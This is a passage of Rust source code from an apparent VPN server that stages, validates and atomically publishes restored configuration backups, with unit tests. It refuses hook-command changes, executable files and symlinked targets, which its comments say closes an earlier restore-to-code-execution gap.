    // panel session into command execution on the next restart. It also bypassed the
    // deliberate rule that `PUT /config` enforces — hooks are file-only, the panel may
    // never set them. Staging lets us apply that same rule to a restore before anything
    // reaches the live directory.
    let staging = format!("/etc/qeli/.restore-staging-{uniq}");
    let _ = std::fs::remove_dir_all(&staging);
    // Staging briefly holds the extracted identity keys / user hashes — create it
    // 0700 so no local user can read them out of it mid-restore.
    let mk_staging = {
        #[cfg(unix)]
        {
            use std::os::unix::fs::DirBuilderExt;
            std::fs::DirBuilder::new().mode(0o700).create(&staging)
        }
        #[cfg(not(unix))]
        {
            std::fs::create_dir(&staging)
        }
    };
    if let Err(e) = mk_staging {
        cleanup();
        return Err(format!("cannot create the staging directory: {e}").into());
    }
    let stage_cleanup = || {
        let _ = std::fs::remove_dir_all(&staging);
    };
    let extracted = extract_archive(tmp, Path::new(&staging), until, None);
    cleanup();
    if let Err(error) = extracted {
        stage_cleanup();
        return Err(error.into());
    }

    let history = Path::new(&staging).join(STATS_MEMBER);
    if let Some(stats) = statistics {
        if !has_statistics {
            stage_cleanup();
            return Err("Archive does not contain statistics".into());
        }
        if let Err(error) = stats.validate_snapshot(&history) {
            stage_cleanup();
            return Err(format!("Invalid statistics snapshot: {error}").into());
        }
    }
    let count = count - usize::from(has_statistics);
    let staged_root = format!("{staging}/qeli");
    if let Err(e) = vet_staged_tree_with_hooks(&staged_root, config_path, retained_hooks) {
        stage_cleanup();
        return Err(e.into());
    }
    let network_check = (|| -> Result<(), String> {
        let relative = qeli_relative_path(config_path).ok_or("invalid active config path")?;
        let raw =
            crate::server::read_config_text(std::path::Path::new(&staged_root).join(relative))
                .map_err(|error| error.to_string())?;
        let config = crate::config::parse_server_config(&raw).map_err(|error| error.to_string())?;
        crate::server::preflight::run_until(&config, until).map_err(|error| {
            format!("refused: restored config conflicts with host networking: {error}")
        })
    })();
    if let Err(error) = network_check {
        stage_cleanup();
        return Err(error.into());
    }
    if let Err(error) = normalize_staged_permissions(std::path::Path::new(&staged_root)) {
        stage_cleanup();
        return Err(format!("cannot normalize restored config/key permissions: {error}").into());
    }
    let staged_path = Path::new(&staged_root);
    let live_path = Path::new(MANAGED_BACKUP_ROOT);
    if let Err(error) = vet_publish_shape(staged_path, live_path) {
        stage_cleanup();
        return Err(error.into());
    }
    let prune_plan = if exact {
        let hooks = hook_referenced_files(config_path, retained_hooks);
        match plan_exact_prune(staged_path, live_path, &hooks, until) {
            Ok(plan) => plan,
            Err(error) => {
                stage_cleanup();
                return Err(error.into());
            }
        }
    } else {
        Vec::new()
    };

    if let Err(error) = archive_budget(until) {
        stage_cleanup();
        return Err(error.into());
    }
    let _dependency_guards =
        match lock_restore_dependencies(Path::new(&staged_root), config_path, until) {
            Ok(guards) => guards,
            Err(error) => {
                stage_cleanup();
                return Err(error.into());
            }
        };
    // Snapshot the current state so a bad restore is reversible. If this fails there is
    // no way back, so refuse the restore rather than proceed unprotected — the whole
    // point of the snapshot is that the operator can undo a bad archive.
    let bak = live_path.join(format!(".pre-restore-{uniq}.tgz"));
    let snapshot = {
        let mut command = create_archive_command(Path::new("/etc"), false);
        let _history = if let Some(stats) = statistics {
            match BackupScratch::new()
                .map_err(anyhow::Error::from)
                .and_then(|scratch| {
                    append_statistics(&mut command, stats, &scratch)?;
                    Ok(scratch)
                }) {
                Ok(scratch) => Some(scratch),
                Err(error) => {
                    stage_cleanup();
                    return Err(format!("Cannot save statistics for rollback: {error}").into());
                }
            }
        } else {
            None
        };
        crate::system_command::Command::from(command).output_bounded(until, SNAPSHOT_LIMIT, None)
    };
    let snapshot = match snapshot {
        Ok(output) if output.status.success() => output,
        Ok(output) => {
            cleanup();
            stage_cleanup();
            return Err(format!(
                "refusing to restore: could not take the pre-restore snapshot ({})",
                String::from_utf8_lossy(&output.stderr).trim()
            )
            .into());
        }
        Err(error) => {
            cleanup();
            stage_cleanup();
            return Err(format!(
                "refusing to restore: could not run tar for the pre-restore snapshot ({error})"
            )
            .into());
        }
    };
    if let Err(error) = crate::util::write_atomic_private(&bak, &snapshot.stdout) {
        if crate::util::atomic_write_was_published(&error) {
            discard_unused_restore_snapshot(&bak);
        }
        cleanup();
        stage_cleanup();
        return Err(format!(
            "refusing to restore: could not take the pre-restore snapshot ({error})"
        )
        .into());
    }
    drop(snapshot);

    if let Some(stats) = statistics {
        if let Err(error) = stats.preflight_restore(&history) {
            discard_unused_restore_snapshot(&bak);
            stage_cleanup();
            return Err(format!("Statistics restore preflight failed: {error}").into());
        }
    }
    if let Err(error) = archive_budget(until) {
        discard_unused_restore_snapshot(&bak);
        stage_cleanup();
        return Err(error.into());
    }
    // Publication is the commit boundary: do not abandon half a tree just because
    // the preparation deadline expires during filesystem renames.
    // Vetted — publish. Same filesystem, so each rename is atomic; a failure part-way
    // may leave a mix of old and new files. The snapshot supports manual recovery;
    // extracting it alone does not remove newly introduced files.
    let publication = publish_staged_tree(&staged_root, MANAGED_BACKUP_ROOT)
        .map_err(|error| format!("{error}; live files may be partially restored"))
        .and_then(|()| {
            if !exact {
                return Ok(String::new());
            }
            // Only remove absent files after the staged files have been published.
            let (removed, errors) = prune_absent(prune_plan);
            if errors.is_empty() {
                Ok(format!(
                    " Removed {removed} item(s) not present in the archive."
                ))
            } else {
                Err(format!(
                    "exact cleanup could not remove {} item(s): {}",
                    errors.len(),
                    errors.join("; ")
                ))
            }
        });
    let publication = publication.and_then(|pruned| {
        if let Some(stats) = statistics {
            stats.restore_history(&history).map_err(|error| {
                format!("Configuration published, statistics restore failed: {error}")
            })?;
        }
        Ok(pruned)
    });
    stage_cleanup();
    let pruned = finish_restore_publication(publication, &bak)?;
    let mode = if exact {
        "EXACT restore — files absent from the archive were removed except local operational state and routing hook dependencies."
    } else {
        "OVERLAY restore — files in the archive replaced their live copies. Files absent from the archive were kept. User records are not merged."
    };
    let message = format!(
        "restored {count} file(s) into /etc/qeli (pre-restore backup saved to {}).{pruned} \
         {mode} Restart the server to apply.",
        bak.display()
    );
    Ok(RestoreSuccess {
        message,
        rollback_snapshot: bak.to_string_lossy().into_owned(),
    })
}

fn discard_unused_restore_snapshot(snapshot: &Path) {
    if let Err(error) = std::fs::remove_file(snapshot) {
        if error.kind() != std::io::ErrorKind::NotFound {
            log::warn!(
                "cannot remove unused restore snapshot {}: {error}",
                snapshot.display()
            );
        }
    }
}

fn finish_restore_publication(
    result: Result<String, String>,
    snapshot: &Path,
) -> Result<String, RestoreFailure> {
    prune_pre_restore_snapshots(5, snapshot);
    result.map_err(|error| RestoreFailure {
        error: format!(
            "publishing the restored files failed: {error}; recover from {} before restarting",
            snapshot.display()
        ),
        publication_started: true,
        rollback_snapshot: Some(snapshot.to_string_lossy().into_owned()),
    })
}

/// Reject a staged tree whose CONTENT would be unsafe to publish.
///
/// Two rules, both mirroring controls that already exist elsewhere:
///  * hooks are file-only — a restored config may not introduce or change
///    `post_up`/`post_down` (server) or `password_command` (client profile) relative to
///    what is live today. This is exactly what `PUT /config` enforces; restore was the
///    one panel path that skipped it, and it is the link that made the chain RCE.
///  * a restored server config must still pass `validate_profiles`, so a restore cannot
///    leave the worker crash-looping on a config the panel happily accepted.
///
/// Files under `/etc/qeli` that an EXISTING hook would execute.
///
/// The hook rule enforced in `vet_config_file` stops a restore introducing or changing a
/// hook COMMAND. It does nothing about the script that command points AT: if the live
/// config already has `post_up = /etc/qeli/up.sh`, an archive can ship a new `up.sh`,
/// leave the config byte-identical, and the panel has just written code that runs as root
/// on the next profile start. That is precisely the panel-compromise-to-RCE step the
/// file-only hook rule exists to prevent, so the paths are collected here and refused.
///
/// Only paths inside `/etc/qeli` matter — a hook pointing outside it is not something a
/// restore can reach (and the docs already recommend keeping hooks there).
fn hook_referenced_files(config_path: &str, retained_hooks: &[String]) -> hook_paths::HookFiles {
    let mut out = hook_paths::HookFiles::new(Path::new(MANAGED_BACKUP_ROOT));
    for command in retained_hooks {
        out.add_command(command);
    }
    // The LIVE config path, not a hard-coded one.
    //
    // This read `/etc/qeli/server.conf` literally, so a server started with
    // `-c /etc/qeli/qeli.conf` — or any other name — produced an EMPTY set and the whole
    // gate went inert, silently. `ServerState::config_path` is what every other part of the
    // server uses. (Audit 2026-08-04.)
    if let Ok(text) = crate::server::read_config_text(config_path) {
        if let Ok(cfg) = crate::config::parse_server_config(&text) {
            for p in &cfg.profiles {
                out.add_command(&p.routing.post_up);
                out.add_command(&p.routing.post_down);
            }
        }
    }
    out
}

/// Return a safe, normal-component path relative to `/etc/qeli`. Parent traversal,
/// an additional root, or a platform prefix are not archive members and are rejected.
fn qeli_relative_path(path: &str) -> Option<std::path::PathBuf> {
    let relative = std::path::Path::new(path).strip_prefix("/etc/qeli").ok()?;
    if relative.as_os_str().is_empty()
        || !relative
            .components()
            .all(|component| matches!(component, std::path::Component::Normal(_)))
    {
        None
    } else {
        Some(relative.to_path_buf())
    }
}

/// Managed dependencies must come from staging, even in overlay mode. Checking live
/// files would approve an incomplete archive and exact restore could delete the pin.
fn restore_dependency_path(
    root: &Path,
    path: &str,
    label: &str,
) -> Result<std::path::PathBuf, String> {
    let path_ref = Path::new(path);
    if !path_ref.is_absolute() {
        return Err(format!(
            "refused: restored {label} path '{path}' must be absolute"
        ));
    }
    if path_ref.strip_prefix(MANAGED_BACKUP_ROOT).is_ok() {
        let relative = qeli_relative_path(path)
            .ok_or_else(|| format!("refused: unsafe restored {label} path '{path}'"))?;
        Ok(root.join(relative))
    } else {
        Ok(path_ref.to_path_buf())
    }
}

fn vet_restored_runtime_files(
    root: &Path,
    config: &crate::config::server::ServerConfig,
) -> Result<(), String> {
    use std::io::Read;
    for profile in &config.profiles {
        let label = format!("identity key for profile '{}'", profile.name);
        let path =
            restore_dependency_path(root, &crate::server::profile_identity_path(profile), &label)?;
        if !profile.enabled && file_is_missing(&path) {
            continue;
        }
        let mut options = std::fs::OpenOptions::new();
        options.read(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            options.custom_flags(libc::O_NONBLOCK | libc::O_CLOEXEC);
        }
        let file = options.open(&path).map_err(|error| {
            format!(
                "refused: restored {label} '{}' is unavailable: {error}",
                path.display()
            )
        })?;
        let metadata = file
            .metadata()
            .map_err(|error| format!("refused: inspect restored {label}: {error}"))?;
        if !metadata.is_file() || metadata.len() != 32 {
            return Err(format!(
                "refused: restored {label} must be a regular 32-byte file"
            ));
        }
        let mut bytes = Vec::new();
        file.take(33)
            .read_to_end(&mut bytes)
            .map_err(|error| format!("refused: read restored {label}: {error}"))?;
        if bytes.len() != 32 {
            return Err(format!(
                "refused: restored {label} changed length while reading"
            ));
        }
    }
    if config.web.enabled && config.web.tls {
        let mut web = config.web.clone();
        for (path, default, label) in [
            (
                &mut web.tls_cert,
                "/etc/qeli/web-tls-cert.pem",
                "panel TLS certificate",
            ),
            (
                &mut web.tls_key,
                "/etc/qeli/web-tls-key.pem",
                "panel TLS private key",
            ),
        ] {
            let resolved =
                restore_dependency_path(root, if path.is_empty() { default } else { path }, label)?;
            *path = resolved.to_string_lossy().into_owned();
        }
        // Explicit staged paths require an existing, matching PEM pair. Never generate
        // a new panel identity to mask missing files in the uploaded backup.
        crate::server::web::tls::check_config_files(&web)
            .map_err(|error| format!("refused: restored panel TLS material is invalid: {error}"))?;
    }
    Ok(())
}

#[cfg(test)]
fn vet_staged_tree(root: &str, config_path: &str) -> Result<(), String> {
    vet_staged_tree_with_hooks(root, config_path, &[])
}

fn vet_staged_tree_with_hooks(
    root: &str,
    config_path: &str,
    retained_hooks: &[String],
) -> Result<(), String> {
    // The live server accepts an arbitrary config filename.  Validate that exact
    // staged path as a server config even when it is `server.ini`/`qeli.cfg`; an
    // extension-based gate is not a security boundary.
    let config_is_under_qeli = std::path::Path::new(config_path)
        .strip_prefix("/etc/qeli")
        .is_ok();
    if config_is_under_qeli && qeli_relative_path(config_path).is_none() {
        return Err(format!(
            "refused: active server config path '{config_path}' is not a normal path below /etc/qeli"
        ));
    }
    if let Some(relative) = qeli_relative_path(config_path) {
        let staged_path = std::path::Path::new(root).join(&relative);
        if staged_path.is_file() {
            let staged = crate::server::read_config_text(&staged_path)
                .map_err(|e| format!("cannot read staged '{}': {e}", relative.display()))?;
            let live = read_live_config_for_restore(&staged, std::path::Path::new(config_path))?;
            vet_server_config(&relative.to_string_lossy(), &staged, &live)?;

            // The restored main config is authoritative. Runtime merges its external users
            // database with inline users/groups, so the external dependency is mandatory even
            // when inline entries exist. Otherwise restore silently loses part of the ACL.
            let staged_config = crate::config::parse_server_config(&staged).map_err(|e| {
                format!(
                    "refused: active server config '{}' could not be parsed after validation: {e}",
                    relative.display()
                )
            })?;
            let users_claims_qeli = std::path::Path::new(&staged_config.auth.users_file)
                .strip_prefix("/etc/qeli")
                .is_ok();
            if users_claims_qeli && qeli_relative_path(&staged_config.auth.users_file).is_none() {
                return Err(format!(
                    "refused: active server config '{}' contains unsafe users_file path '{}'",
                    relative.display(),
                    staged_config.auth.users_file
                ));
            }
            let users = if let Some(users_relative) =
                qeli_relative_path(&staged_config.auth.users_file)
            {
                let users_path = std::path::Path::new(root).join(&users_relative);
                if users_path.is_file() {
                    let content = std::fs::read_to_string(&users_path).map_err(|e| {
                        format!(
                            "cannot read staged users database '{}': {e}",
                            users_relative.display()
                        )
                    })?;
                    crate::config::users::UsersDb::parse_strict(&content, &users_relative).map_err(
                        |e| {
                            format!(
                                "refused: users database '{}' is invalid: {e}",
                                users_relative.display()
                            )
                        },
                    )?
                } else {
                    return Err(format!(
                        "refused: active server config '{}' requires users database '{}', but the archive does not contain it",
                        relative.display(),
                        users_relative.display()
                    ));
                }
            } else {
                // Restore cannot replace a users file outside /etc/qeli, but a newly
                // restored main config can start referring to one. Validate the actual
                // dependency now; load_users_db refuses an existing corrupt file even
                // when inline users are also present.
                match crate::config::users::UsersDb::load(&staged_config.auth.users_file) {
                    Ok(users) => users,
                    Err(error) => {
                        return Err(format!(
                            "refused: active server config '{}' refers to unusable users database '{}': {error}",
                            relative.display(),
                            staged_config.auth.users_file
                        ));
                    }
                }
            };
            crate::server::effective_users_from_external(&staged_config, users).map_err(
                |error| format!("refused: restored config/users are incompatible: {error}"),
            )?;
            vet_restored_runtime_files(Path::new(root), &staged_config)?;
        } else {
            return Err(format!(
                "refused: archive does not contain the active server config '{}'",
                relative.display()
            ));
        }
    }
    // A restored config tree must not reintroduce the retired JSON notification sidecar.
    let legacy_notify = std::path::Path::new(root).join("notify.json");
    if legacy_notify
        .try_exists()
        .map_err(|error| format!("staged tree unreadable: {error}"))?
    {
        return Err(
            "refused: archive contains notify.json; convert notification settings to notify.ini before restoring"
                .into(),
        );
    }
    // Keep the same trust and INI checks as runtime. Invalid log filters remain
    // editable and pause only the affected channel's log forwarding.
    crate::config::notify::load_editable_path_with_raw(
        &std::path::Path::new(root).join("notify.ini"),
    )
    .map_err(|error| format!("refused: restored notification config is invalid: {error}"))?;
    let hook_files = hook_referenced_files(config_path, retained_hooks);
    vet_staged_dir(
        std::path::Path::new(root),
        std::path::Path::new("/etc/qeli"),
        &hook_files,
    )
}

#[cfg(unix)]
fn normalize_staged_permissions(root: &std::path::Path) -> std::io::Result<()> {
    use std::os::unix::fs::PermissionsExt;

    for entry in std::fs::read_dir(root)? {
        let entry = entry?;
        let path = entry.path();
        let metadata = entry.metadata()?;
        if metadata.is_dir() {
            normalize_staged_permissions(&path)?;
        } else {
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o600))?;
        }
    }
    std::fs::set_permissions(root, std::fs::Permissions::from_mode(0o700))
}

#[cfg(not(unix))]
fn normalize_staged_permissions(_root: &std::path::Path) -> std::io::Result<()> {
    Ok(())
}
fn vet_staged_dir(
    root: &std::path::Path,
    live_root: &std::path::Path,
    hook_files: &hook_paths::HookFiles,
) -> Result<(), String> {
    let entries = std::fs::read_dir(root).map_err(|e| format!("staged tree unreadable: {e}"))?;
    for entry in entries {
        let entry = entry.map_err(|error| format!("cannot inspect staged entry: {error}"))?;
        let path = entry.path();
        let name = entry.file_name().to_string_lossy().into_owned();
        if name == ".config-history"
            || name.starts_with(".pre-restore-")
            || name.starts_with(".restore-upload-")
            || name.starts_with(".restore-staging-")
        {
            return Err(format!(
                "refused: archive contains local operational state '{name}'"
            ));
        }
        // Refuse to replace a file an existing hook executes — see hook_referenced_files.
        if hook_files.contains(&name) {
            return Err(format!(
                "refused: '{name}' is executed by a routing.post_up/post_down hook in a live or retained                  worker configuration. Replacing it through a restore would run panel-supplied code as root,                  which the file-only hook rule exists to prevent. Update it on the server, or                  point the hook outside /etc/qeli."
            ));
        }
        let md = match entry.metadata() {
            Ok(m) => m,
            Err(e) => return Err(format!("cannot stat staged '{name}': {e}")),
        };
        if md.is_dir() {
            // identity/ and friends: recurse, same rules.
            vet_staged_dir(&path, &live_root.join(&name), hook_files)?;
            continue;
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            if md.permissions().mode() & 0o111 != 0 {
                return Err(format!(
                    "refused: '{name}' is executable — a qeli backup holds configs and keys, \
                     never programs"
                ));
            }
        }
        if !name.ends_with(".conf") && !name.ends_with(".ini") {
            continue; // keys, usage.json, … carry no executable semantics
        }
        if name == "notify.ini" {
            continue;
        }
        let text = match std::fs::read_to_string(&path) {
            Ok(t) => t,
            Err(e) => return Err(format!("cannot read staged '{name}': {e}")),
        };
        let live_path = live_root.join(&name);
        let live = read_live_config_for_restore(&text, &live_path)?;
        vet_config_file(&name, &text, &live)?;
    }
    Ok(())
}

/// Restoring a file with an unchanged hook still changes its trust: the staged
/// file is normalized to mode 0600. The live command must have come from a
/// trusted inode, or a writable/symlinked live config could authorize itself.
fn read_live_config_for_restore(
    staged: &str,
    live_path: &std::path::Path,
) -> Result<String, String> {
    let server_commands = crate::config::parse_server_config(staged).is_ok_and(|config| {
        config.profiles.iter().any(|profile| {
            !profile.routing.post_up.is_empty() || !profile.routing.post_down.is_empty()
        })
    });
    let client_commands = crate::config::parse_client_config_strict(staged).is_ok_and(|config| {
        config
            .auth
            .password_command
            .as_deref()
            .is_some_and(|cmd| !cmd.is_empty())
            || !config.routing.post_up.is_empty()
            || !config.routing.post_down.is_empty()
    });
    if !server_commands && !client_commands {
        // The live file only authorizes unchanged commands. Without staged
        // commands, even a corrupt or missing live config can be repaired.
        return Ok(String::new());
    }
    let source = match crate::server::read_config_source(live_path) {
        Ok(source) => source,
        // The existing hook-diff check rejects a command with no live counterpart
        // and gives the operator the more useful post_up/password_command error.
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(String::new()),
        Err(error) => {
            return Err(format!(
                "refused: cannot trust live command source '{}': {error}",
                live_path.display()
            ))
        }
    };
    source
        .require_trusted_file_output("restoring unchanged config commands")
        .map_err(|error| format!("refused: {error}"))?;
    Ok(source.text().to_owned())
}

/// Apply the hook/validation rules to one staged `.conf`, given the file it would
/// replace (empty when it is a new file).
fn vet_server_config(name: &str, staged: &str, live: &str) -> Result<(), String> {
    if staged.len() as u64 > crate::server::MAX_SERVER_INI_BYTES {
        return Err(format!(
            "refused: server config '{name}' is {} bytes; maximum is {}",
            staged.len(),
            crate::server::MAX_SERVER_INI_BYTES
        ));
    }
    let (config, findings) = crate::config::parse_server_config_reporting(staged)
        .map_err(|e| format!("refused: server config '{name}' is invalid: {e}"))?;
    if !findings.is_empty() {
        return Err(format!(
            "refused: server config '{name}' contains unsupported or unreadable settings: {}",
            findings.join("; ")
        ));
    }
    let live_config = crate::config::parse_server_config(live).ok();
    for profile in &config.profiles {
        if profile.routing.post_up.is_empty() && profile.routing.post_down.is_empty() {
            continue;
        }
        let unchanged = live_config
            .as_ref()
            .and_then(|current| {
                current
                    .profiles
                    .iter()
                    .find(|candidate| candidate.name == profile.name)
            })
            .is_some_and(|current| {
                current.routing.post_up == profile.routing.post_up
                    && current.routing.post_down == profile.routing.post_down
            });
        if !unchanged {
            return Err(format!(
                "refused: '{name}' profile '{}' introduces or changes routing.post_up/post_down",
                profile.name
            ));
        }
    }
    crate::server::validate_profiles(&config)
        .map_err(|e| format!("refused: '{name}' would not start: {e}"))?;
    crate::config::users::UsersDb {
        users: config.auth.users.clone(),
        groups: config.auth.groups.clone(),
    }
    .validate_access_controls()
    .map_err(|e| format!("refused: '{name}' has invalid inline access controls: {e}"))?;
    Ok(())
}

fn vet_config_file(name: &str, staged: &str, live: &str) -> Result<(), String> {
    if staged
        .lines()
        .map(str::trim)
        .any(|line| line.starts_with("[user:") || line.starts_with("[group:"))
        && !staged
            .lines()
            .map(str::trim)
            .any(|line| line.starts_with("[profile:"))
    {
        return crate::config::users::UsersDb::parse_strict(staged, name)
            .map(|_| ())
            .map_err(|e| format!("refused: users database '{name}' is invalid: {e}"));
    }
    if crate::config::parse_server_config(staged).is_ok_and(|config| !config.profiles.is_empty()) {
        return vet_server_config(name, staged, live);
    }
    // An empty users database is valid and intentionally has no `[user:*]`
    // marker. Accept any file whose complete key set is consumed by UsersDb.
    if crate::config::users::UsersDb::parse_strict(staged, name).is_ok() {
        return Ok(());
    }
    // Otherwise treat it as a client profile.
    if let Ok(c) = crate::config::parse_client_config_strict(staged) {
        let live_c = crate::config::parse_client_config(live).ok();
        let staged_hooks = (
            c.auth.password_command.clone().unwrap_or_default(),
            c.routing.post_up.clone(),
            c.routing.post_down.clone(),
        );
        if !staged_hooks.0.is_empty() || !staged_hooks.1.is_empty() || !staged_hooks.2.is_empty() {
            let unchanged = live_c.is_some_and(|l| {
                l.auth.password_command.as_deref().unwrap_or_default() == staged_hooks.0.as_str()
                    && l.routing.post_up == staged_hooks.1
                    && l.routing.post_down == staged_hooks.2
            });
            if !unchanged {
                return Err(format!(
                    "refused: client profile '{name}' sets password_command/post_up/post_down, \
                     which execute commands on whoever imports it. These cannot be introduced \
                     through the panel."
                ));
            }
        }
        return Ok(());
    }
    Err(format!(
        "refused: '{name}' is a .conf file but is not a valid qeli server, client or users config"
    ))
}

/// Prove that publishing cannot walk through a live symlink or fail halfway on
/// a file/directory type mismatch. In exact mode, the current top-level pruner
/// can remove an entire absent directory, but it deliberately does not recurse
/// into directories present in both trees.
fn vet_publish_shape(staged: &Path, live: &Path) -> Result<(), String> {
    let live_root_meta = match std::fs::symlink_metadata(live) {
        Ok(metadata) => Some(metadata),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => None,
        Err(error) => return Err(format!("cannot inspect live restore target: {error}")),
    };
    if live_root_meta
        .as_ref()
        .is_some_and(|metadata| metadata.file_type().is_symlink())
    {
        return Err(format!(
            "refused: live restore target '{}' is a symlink",
            live.display()
        ));
    }

    let entries = std::fs::read_dir(staged)
        .map_err(|error| format!("staged tree unreadable during publish check: {error}"))?;
    for entry in entries {
        let entry = entry.map_err(|error| format!("cannot inspect staged entry: {error}"))?;
        let staged_path = entry.path();
        let live_path = live.join(entry.file_name());
        let staged_meta = std::fs::symlink_metadata(&staged_path).map_err(|error| {
            format!("cannot inspect staged '{}': {error}", staged_path.display())
        })?;
        let live_meta = match std::fs::symlink_metadata(&live_path) {
            Ok(metadata) => Some(metadata),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => None,
            Err(error) => {
                return Err(format!(
                    "cannot inspect live restore target '{}': {error}",
                    live_path.display()
                ))
            }
        };
        if live_meta
            .as_ref()
            .is_some_and(|metadata| metadata.file_type().is_symlink())
        {
            return Err(format!(
                "refused: live restore target '{}' is a symlink",
                live_path.display()
            ));
        }
        if let Some(live_meta) = &live_meta {
            if staged_meta.is_dir() != live_meta.is_dir() {
                return Err(format!(
                    "refused: staged/live type mismatch at '{}'",
                    live_path.display()
                ));
            }
        }
        if staged_meta.is_dir() && live_meta.is_some() {
            vet_publish_shape(&staged_path, &live_path)?;
        }
    }

    Ok(())
}

/// Move every staged file into `dest`, creating directories as needed. Same
/// filesystem, so each `rename` is atomic.
fn publish_staged_tree(root: &str, dest: &str) -> std::io::Result<()> {
    std::fs::create_dir_all(dest)?;
    for entry in std::fs::read_dir(root)? {
        let entry = entry?;
        // A restored lock inode would split flock participants across two files
        // while a save or restore is in progress. Locks are operational state.
        if entry.file_name().to_string_lossy().ends_with(".lock") {
            continue;
        }
        let from = entry.path();
        let to = format!("{dest}/{}", entry.file_name().to_string_lossy());
        if entry.metadata()?.is_dir() {
            publish_staged_tree(&from.to_string_lossy(), &to)?;
        } else {
            std::fs::rename(&from, &to)?;
        }
    }
    Ok(())
}

/// Keep only the `keep` newest `.pre-restore-*.tgz` snapshots in /etc/qeli so
/// repeated restores don't grow the config dir without bound. The timestamp is
/// measured from file modification time. Sequence digits and PID are not chronology;
/// never rotate the snapshot referenced by the current response.
fn prune_pre_restore_snapshots(keep: usize, preserve: &Path) {
    let Some(directory) = preserve.parent() else {
        return;
    };
    let scan = (|| -> std::io::Result<Vec<_>> {
        let mut snaps = Vec::new();
        for entry in std::fs::read_dir(directory)? {
            let entry = entry?;
            let name = entry.file_name();
            let Some(name) = name.to_str() else {
                continue;
            };
            if !name.starts_with(".pre-restore-") || !name.ends_with(".tgz") {
                continue;
            }
            let metadata = entry.metadata()?;
            if metadata.is_file() {
                snaps.push((metadata.modified()?, entry.path()));
            }
        }
        Ok(snaps)
    })();
    let Ok(mut snaps) = scan else {
        return;
    };
    if snaps.len() <= keep {
        return;
    }
    snaps.sort();
    let mut remaining = snaps.len();
    for (_, path) in snaps {
        if remaining <= keep {
            break;
        }
        if path != preserve && std::fs::remove_file(path).is_ok() {
            remaining -= 1;
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn failed_publication_prunes_old_snapshots_and_preserves_its_rollback_file() {
        let directory = crate::api_tokens::tests::TestDirectory::new();
        let snapshot = directory.path().join(".pre-restore-current.tgz");
        let write_snapshot = |path: &Path, time| {
            let file = std::fs::File::create(path).unwrap();
            file.set_times(
                std::fs::FileTimes::new().set_modified(UNIX_EPOCH + Duration::from_secs(time)),
            )
            .unwrap();
        };
        // Preserve the returned snapshot even if clock changes make it look oldest.
        write_snapshot(&snapshot, 10);
        for time in 20..26 {
            write_snapshot(
                &directory.path().join(format!(".pre-restore-{time}.tgz")),
                time,
            );
        }
        let unrelated = directory.path().join("manual-backup.tgz");
        std::fs::write(&unrelated, b"keep").unwrap();

        let error =
            finish_restore_publication(Err("fixture write failure".into()), &snapshot).unwrap_err();
        assert!(error.publication_started);
        assert!(error.error.contains("fixture write failure"));
        assert_eq!(error.rollback_snapshot.as_deref(), snapshot.to_str());
        assert!(snapshot.is_file());
        assert!(unrelated.is_file());
        assert!(!directory.path().join(".pre-restore-20.tgz").exists());
        assert!(!directory.path().join(".pre-restore-21.tgz").exists());
        for time in 22..26 {
            assert!(directory
                .path()
                .join(format!(".pre-restore-{time}.tgz"))
                .is_file());
        }

        discard_unused_restore_snapshot(&snapshot);
        assert!(!snapshot.exists());
        assert!(unrelated.is_file());
    }

    #[test]
    fn oversized_server_ini_is_rejected_before_restore_publication() {
        let oversized = "#".repeat(crate::server::MAX_SERVER_INI_BYTES as usize + 1);
        let error = vet_server_config("server.conf", &oversized, "").unwrap_err();
        assert!(error.contains("maximum is 16777216"));
    }

    #[test]
    fn restore_rejects_legacy_notification_json_before_publication() {
        let dir = std::env::temp_dir().join(format!(
            "qeli-restore-notify-json-{}-{}",
            std::process::id(),
            rand::random::<u64>()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("server.ini"), srv("")).unwrap();
        std::fs::write(dir.join("users.conf"), "").unwrap();
        std::fs::create_dir_all(dir.join("identity")).unwrap();
        std::fs::write(dir.join("identity/p.key"), [7u8; 32]).unwrap();
        std::fs::write(dir.join("notify.json"), "{}").unwrap();
        let error = vet_staged_tree(dir.to_str().unwrap(), "/etc/qeli/server.ini").unwrap_err();
        assert!(error.contains("archive contains notify.json"), "{error}");
        std::fs::remove_file(dir.join("notify.json")).unwrap();
        std::fs::write(
            dir.join("notify.ini"),
            "[webhook]\nenabled=true\nlog_filter=warn:[\n",
        )
        .unwrap();
        vet_staged_tree(dir.to_str().unwrap(), "/etc/qeli/server.ini").unwrap();
        std::fs::write(dir.join("notify.ini"), "[webhook]\nenabled=invalid\n").unwrap();
        let error = vet_staged_tree(dir.to_str().unwrap(), "/etc/qeli/server.ini").unwrap_err();
        assert!(error.contains("invalid"), "{error}");
        std::fs::remove_dir_all(dir).unwrap();
    }
    #[test]
    fn staged_users_are_validated_against_inline_groups_and_reservations() {
        let dir = std::env::temp_dir().join(format!("qeli-restore-union-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let server = dir.join("server.ini");
        let users = dir.join("users.conf");
        std::fs::write(&server, srv("")).unwrap();
        std::fs::create_dir_all(dir.join("identity")).unwrap();
        std::fs::write(dir.join("identity/p.key"), [7u8; 32]).unwrap();
        std::fs::write(&users, "[user:alice]\npassword_hash=fixture\ngroup=staff\n").unwrap();
        let error = vet_staged_tree(dir.to_str().unwrap(), "/etc/qeli/server.ini").unwrap_err();
        assert!(error.contains("group 'staff' does not exist"), "{error}");
        std::fs::write(
            &server,
            format!("{}\n[group:staff]\nmax_sessions=2\n", srv("")),
        )
        .unwrap();
        assert!(vet_staged_tree(dir.to_str().unwrap(), "/etc/qeli/server.ini").is_ok());
        std::fs::write(&server, srv("pool.reservation.bob=10.0.0.9\n")).unwrap();
        std::fs::write(
            &users,
            "[user:alice]\npassword_hash=fixture\nstatic_ip=10.0.0.9\n",
        )
        .unwrap();
        let error = vet_staged_tree(dir.to_str().unwrap(), "/etc/qeli/server.ini").unwrap_err();
        assert!(error.contains("incompatible"), "{error}");
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn backup_reads_current_configuration_from_the_actual_archive() {
        let dir = std::env::temp_dir().join(format!("qeli-backup-current-{}", std::process::id()));
